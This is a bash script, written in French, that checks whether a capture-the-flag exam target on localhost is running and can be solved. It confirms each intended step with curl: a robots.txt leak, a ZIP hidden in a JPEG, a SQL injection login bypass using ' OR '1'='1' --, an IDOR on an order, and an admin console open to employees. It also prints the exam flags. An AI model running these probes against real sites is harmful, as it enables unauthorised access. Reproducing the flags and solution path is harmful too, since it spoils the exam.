#!/usr/bin/env bash
# Vérifie que la cible d'examen est lancée et que toute la chaîne est exploitable.
# Usage : bash verifier-examen.sh [base_url]   (défaut: http://localhost:985)
set -u
B="${1:-http://localhost:985}"
CJ="$(mktemp)"
ok=0; ko=0
chk() { if [ "$1" = "$2" ]; then echo "  OK   $3"; ok=$((ok+1)); else echo "  ÉCHEC $3 (attendu: $2, obtenu: $1)"; ko=$((ko+1)); fi; }

echo "== Cible : $B =="

echo "[1] Service web répond"
code=$(curl -s -o /dev/null -w '%{http_code}' "$B/")
chk "$code" "200" "vitrine HTTP 200"

echo "[2] OSINT"
curl -s "$B/robots.txt" | grep -q "/interne/" && chk ok ok "robots.txt révèle /interne/" || chk "" ok "robots.txt révèle /interne/"
curl -s "$B/interne/" | grep -q "HOUBLON{photo_des_cuves_via_robots}" && chk ok ok "flag page cachée" || chk "" ok "flag page cachée"
curl -s "$B/static/cuves.jpg" -o "$CJ.jpg"
unzip -p "$CJ.jpg" note-interne.txt 2>/dev/null | grep -q "HOUBLON{zip_cache_dans_le_jpeg}" && chk ok ok "zip caché (stégano) extractible" || chk "" ok "zip caché (stégano) extractible"

echo "[3] Injection SQL (contournement d'auth)"
code=$(curl -s -c "$CJ" -o /dev/null -w '%{http_code}' --data-urlencode "email=' OR '1'='1' -- " --data-urlencode "motdepasse=x" "$B/connexion")
chk "$code" "302" "login bypass -> 302"
curl -s -b "$CJ" "$B/espace" | grep -q "t.vranckx@houblon-fugitif.be" && chk ok ok "connecté en employé t.vranckx" || chk "" ok "connecté en employé t.vranckx"

echo "[4] Contrôle d'accès"
curl -s -b "$CJ" "$B/api/commandes/1041" | grep -q "HOUBLON{commande_d_un_autre_bar}" && chk ok ok "IDOR commande 1041" || chk "" ok "IDOR commande 1041"
curl -s -b "$CJ" "$B/api/admin/console" | grep -q "HOUBLON{recette_et_marges_exposees}" && chk ok ok "console admin accessible en employé" || chk "" ok "console admin accessible en employé"
code=$(curl -s -o /dev/null -w '%{http_code}' "$B/api/admin/console")
chk "$code" "401" "console admin refuse sans session (401)"

rm -f "$CJ" "$CJ.jpg"
echo "== Bilan : $ok OK, $ko échec(s) =="
[ "$ko" = "0" ] && echo "Cible prête pour l'examen." || echo "Des vérifications ont échoué — voir ci-dessus."
exit "$ko"
